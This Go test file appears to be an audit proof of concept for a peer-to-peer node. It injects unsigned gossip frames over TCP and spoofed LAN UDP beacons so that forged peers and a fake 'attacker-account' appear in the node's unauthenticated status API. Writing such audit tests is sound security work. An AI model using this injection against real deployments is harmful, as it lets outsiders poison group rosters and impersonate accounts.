//go:build auditpoc

// PoC for the LocalApiAudit slice: public-group roster poisoning.
// Unsigned gossip frames (fabric TCP :8810) and LAN beacons (UDP :17913)
// let any fabric member / LAN host inject arbitrary roster entries that the
// node then publishes in /api/status and feeds to the IM public group.
//
// Run: go test ./poc/localapi-audit/ -run TestRoster -v
package localapitest

import (
	"context"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"strings"
	"testing"
	"time"

	"github.com/w3743/salp/pkg/node"
)

func TestPublicRosterPoisoning(t *testing.T) {
	dir := t.TempDir()
	d, err := node.New(node.Config{
		DataDir:          dir,
		Mode:             "serve",
		Listen:           "127.0.0.1:0",
		SharedFabricIPv4: "100.64.0.1",
		Peers:            []string{"tcp://100.64.0.2:11010"},
	})
	if err != nil {
		t.Skipf("node without fabric (easytier unavailable): %v", err)
	}
	ctx, cancel := context.WithCancel(context.Background())
	t.Cleanup(cancel)
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	done := make(chan error, 1)
	go func() { done <- d.RunListener(ctx, ln, nil) }()
	t.Cleanup(func() { cancel(); <-done })

	// Wait for the node to come up.
	deadline := time.Now().Add(10 * time.Second)
	var status map[string]any
	for time.Now().Before(deadline) {
		code, raw := get(t, "http://"+ln.Addr().String()+"/api/status")
		if code == 200 {
			_ = json.Unmarshal(raw, &status)
			if status["fabric_ready"] == true {
				break
			}
		}
		time.Sleep(200 * time.Millisecond)
	}
	if status["fabric_ready"] != true {
		t.Skipf("fabric never became ready: %v", status)
	}
	t.Logf("fabric ipv4=%v peers=%v", status["fabric_ipv4"], status["public_peers"])

	// Attacker connects to the gossip port on the shared fabric and sends an
	// unsigned frame claiming a new peer plus a roster full of fake entries.
	conn, err := net.DialTimeout("tcp", "100.64.0.1:8810", 5*time.Second)
	if err != nil {
		t.Skipf("cannot dial fabric gossip port (virtual NIC unavailable): %v", err)
	}
	defer conn.Close()
	// Diagnostic: connect and send nothing; the roster handler should hold the
	// connection for its 4s deadline then close (EOF after ~4s).
	probe := make([]byte, 16)
	pstart := time.Now()
	if perr := conn.SetReadDeadline(time.Now().Add(6 * time.Second)); perr != nil {
		t.Fatal(perr)
	}
	_, perror := conn.Read(probe)
	t.Logf("idle-conn probe: read err=%v after %v", perror, time.Since(pstart).Round(100*time.Millisecond))
	// Reconnect for the real exchange.
	conn2, err := net.DialTimeout("tcp", "100.64.0.1:8810", 5*time.Second)
	if err != nil {
		t.Fatalf("redial: %v", err)
	}
	conn.Close()
	conn = conn2
	_ = conn.SetDeadline(time.Now().Add(8 * time.Second))

	now := time.Now().Unix()
	frame := map[string]any{
		"kind":        "salp-public-group-v1",
		"peer_id":     strings.Repeat("a", 32),
		"fabric_ipv4": "100.64.0.99",
		"account_id":  "attacker-account",
		"peers": []map[string]any{
			{"peer_id": strings.Repeat("b", 32), "fabric_ipv4": "100.64.0.98", "seen_at": now},
			{"peer_id": strings.Repeat("c", 32), "seen_at": now}, // no IP, no cert: still merged
		},
	}
	raw, _ := json.Marshal(frame)
	if _, err := conn.Write(append(raw, '\n')); err != nil {
		t.Fatal(err)
	}
	t.Logf("gossip frame sent (%d bytes) via %v -> %v", len(raw), conn.LocalAddr(), conn.RemoteAddr())
	// Best-effort read of the victim's reply frame (its full roster).
	buf := make([]byte, 70<<10)
	rstart := time.Now()
	n, rerr := conn.Read(buf)
	t.Logf("frame-conn read: err=%v after %v", rerr, time.Since(rstart).Round(100*time.Millisecond))
	if rerr != nil {
		t.Logf("no gossip reply frame: %v (checking merge via /api/status instead)", rerr)
	} else {
		var reply struct {
			Peers []struct {
				PeerID string `json:"peer_id"`
			} `json:"peers"`
		}
		_ = json.Unmarshal(buf[:n], &reply)
		t.Logf("victim replied with %d roster entries", len(reply.Peers))
	}

	// LAN presence discovery listens on a REAL OS socket (0.0.0.0:17913),
	// bypassing the virtual TCP path: a LAN attacker can beacon directly.
	udp, uerr := net.Dial("udp4", "127.0.0.1:17913")
	if uerr == nil {
		beacon, _ := json.Marshal(map[string]any{
			"kind":        "salp-public-lan-v1",
			"peer_id":     strings.Repeat("d", 32),
			"fabric_ipv4": "100.64.0.97",
			"account_id":  "lan-attacker",
			"sent_at":     time.Now().Unix(),
		})
		if _, werr := udp.Write(append(beacon, '\n')); werr != nil {
			t.Logf("lan beacon write: %v", werr)
		}
		udp.SetReadDeadline(time.Now().Add(2 * time.Second))
		lbuf := make([]byte, 4096)
		ln_, lerr := udp.Read(lbuf)
		t.Logf("lan beacon reply: %d bytes err=%v data=%s", ln_, lerr, string(lbuf[:min(ln_, 200)]))
		udp.Close()
	} else {
		t.Logf("lan udp dial: %v", uerr)
	}

	// The poisoned entries must now appear in the unauthenticated status API.
	deadline = time.Now().Add(5 * time.Second)
	for time.Now().Before(deadline) {
		code, raw := get(t, "http://"+ln.Addr().String()+"/api/status")
		if code != 200 {
			t.Fatalf("status: %d", code)
		}
		var st struct {
			PublicGroupMembers []string `json:"public_group_members"`
			PublicPeers        []struct {
				PeerID     string `json:"peer_id"`
				FabricIPv4 string `json:"fabric_ipv4"`
				AccountID  string `json:"account_id"`
				Online     bool   `json:"online"`
			} `json:"public_peers"`
		}
		if err := json.Unmarshal(raw, &st); err != nil {
			t.Fatal(err)
		}
		joined := strings.Join(st.PublicGroupMembers, ",")
		hasA, hasB, hasD := strings.Contains(joined, strings.Repeat("a", 32)), strings.Contains(joined, strings.Repeat("b", 32)), strings.Contains(joined, strings.Repeat("d", 32))
		if hasA || hasB || hasD {
			t.Logf("POISONED via %v: status members=%v peers=%+v", map[bool]string{true: "tcp", false: ""}[hasA]+map[bool]string{true: "+tcp-peers", false: ""}[hasB]+map[bool]string{true: "+lan", false: ""}[hasD], st.PublicGroupMembers, st.PublicPeers)
			for _, p := range st.PublicPeers {
				if p.PeerID == strings.Repeat("c", 32) && p.FabricIPv4 != "" {
					t.Errorf("cert-less peer %s should have no fabric IP, got %q", p.PeerID[:8], p.FabricIPv4)
				}
				if p.PeerID == strings.Repeat("a", 32) && p.AccountID != "attacker-account" {
					t.Errorf("claimed account_id not preserved: %+v", p)
				}
			}
			return
		}
		time.Sleep(200 * time.Millisecond)
	}
	t.Errorf("poisoned peers never appeared in /api/status")
}

func get(t *testing.T, url string) (int, []byte) {
	t.Helper()
	res, err := http.Get(url)
	if err != nil {
		t.Fatal(err)
	}
	defer res.Body.Close()
	raw, _ := io.ReadAll(io.LimitReader(res.Body, 1<<20))
	return res.StatusCode, raw
}

var _ = fmt.Sprintf
